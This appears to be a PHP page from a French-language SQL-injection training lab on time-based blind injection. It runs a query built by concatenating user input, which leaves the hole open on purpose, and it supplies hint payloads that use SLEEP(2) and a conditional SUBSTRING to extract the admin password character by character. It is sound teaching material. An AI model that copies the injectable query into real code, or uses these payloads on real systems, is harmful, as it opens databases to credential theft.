<?php
require_once __DIR__ . '/../src/Database.php';
$pdo = Database::getConnection();

$name = $_GET['name'] ?? '';
$elapsed = null;
$error = '';
$sql = '';

if (isset($_GET['name'])) {
    try {
        $start = microtime(true);
        $sql = "SELECT id FROM products WHERE name = '$name'";
        $pdo->query($sql)->fetch();
        $elapsed = microtime(true) - $start;
    } catch (PDOException $e) {
        $error = "Une erreur est survenue pendant la recherche.";
    }
}
require_once __DIR__ . '/../src/Layout.php';
Layout::renderHeader("Activité 08 — Blind Temporelle", "Mesure du temps d'exécution SQL", "vuln", "GET ?name=", "blind_time_secure.php");
?>
<section class="card vuln-card">
        <h2>Recherche — Version vulnérable</h2>
        <?php
        $hintPayloads = json_encode([
            ['label' => 'Déclencher une pause de ~2 secondes avec SLEEP(2)', 'value' => "Clavier' AND SLEEP(2) -- -"],
            ['label' => "Pause de ~2s seulement si le 1er caractère du mot de passe admin est 'a'", 'value' => "Clavier' AND IF(SUBSTRING((SELECT password FROM users WHERE username='admin'), 1, 1) = 'a', SLEEP(2), 0) -- -"],
        ], JSON_UNESCAPED_UNICODE);
        $explainItems = json_encode([
            [
                'title' => '1) Confirmer l’injection par délai fixe',
                'code' => "Clavier' AND SLEEP(2) -- -",
                'detail' => "• Requête générée : SELECT id FROM products WHERE name = 'Clavier' AND SLEEP(2) -- -'\n• MySQL évalue d'abord name = 'Clavier' : comme une ligne correspond, il exécute la partie droite SLEEP(2), mettant la requête en pause 2 secondes.\n• Si le produit n'existait pas, SLEEP(2) ne serait jamais appelé."
            ],
            [
                'title' => '2) Exfiltration conditionnelle basée sur le temps',
                'code' => "Clavier' AND IF(SUBSTRING((SELECT password FROM users WHERE username='admin'), 1, 1) = 'a', SLEEP(2), 0) -- -",
                'detail' => "• IF(condition, valeur_si_vrai, valeur_si_faux) exécute SLEEP(2) uniquement si la condition est vraie, et retourne immédiatement 0 sinon.\n• En mesurant le temps de réponse (~2.000 s vs ~0.001 s), l'attaquant déduit si le 1er caractère du mot de passe d'admin est 'a', même si la page affiche toujours le même texte."
            ],
        ], JSON_UNESCAPED_UNICODE);
        ?>
        <button class="hint-button" type="button"
                data-hint-title="Indice — Blind Temporelle"
                data-hint-target="#name"
                data-hint="Injectez un délai MySQL avec SLEEP(2) : Clavier' AND SLEEP(2) -- - et observez le temps de réponse (~2.000 secondes)."
                data-hint-payloads="<?= htmlspecialchars($hintPayloads, ENT_QUOTES, 'UTF-8') ?>">
            Indice
        </button>
        <form method="GET">
            <label for="name">Nom du produit</label>
            <input type="text" id="name" name="name" value="<?= htmlspecialchars($name) ?>" placeholder="Exemple : Clavier">
            <button type="submit">Rechercher</button>
        </form>
        <?php if ($sql !== ''): ?>
            <h3>Requête SQL exécutée</h3>
            <pre><?= htmlspecialchars($sql) ?></pre>
        <?php endif; ?>
        <?php if ($elapsed !== null): ?>
            <div class="message success">
                Recherche terminée.<br>
                Temps de réponse : <strong><?= number_format($elapsed, 3) ?> secondes</strong>
            </div>
        <?php endif; ?>
        <?php if ($error !== ''): ?>
            <div class="message error"><?= htmlspecialchars($error) ?></div>
        <?php endif; ?>
        <div class="explain-actions">
            <button class="explain-button" type="button"
                    data-explain-title="Explication — Blind SQLi Temporelle"
                    data-explain-heading="Analyse de la faille et des payloads"
                    data-explain-summary="Pourquoi c'est vulnérable :&#10;Même si la réponse HTTP est totalement identique (aucune donnée ni différence booléenne visible), la concaténation de $name dans WHERE name = '$name' permet d'exécuter des fonctions SQL coûteuses en temps comme SLEEP() ou BENCHMARK(). Le chronomètre devient un canal auxiliaire d'exfiltration."
                    data-explain-items="<?= htmlspecialchars($explainItems, ENT_QUOTES, 'UTF-8') ?>">
                Explication
            </button>
        </div>
        <?php Layout::renderFooter(true); ?>


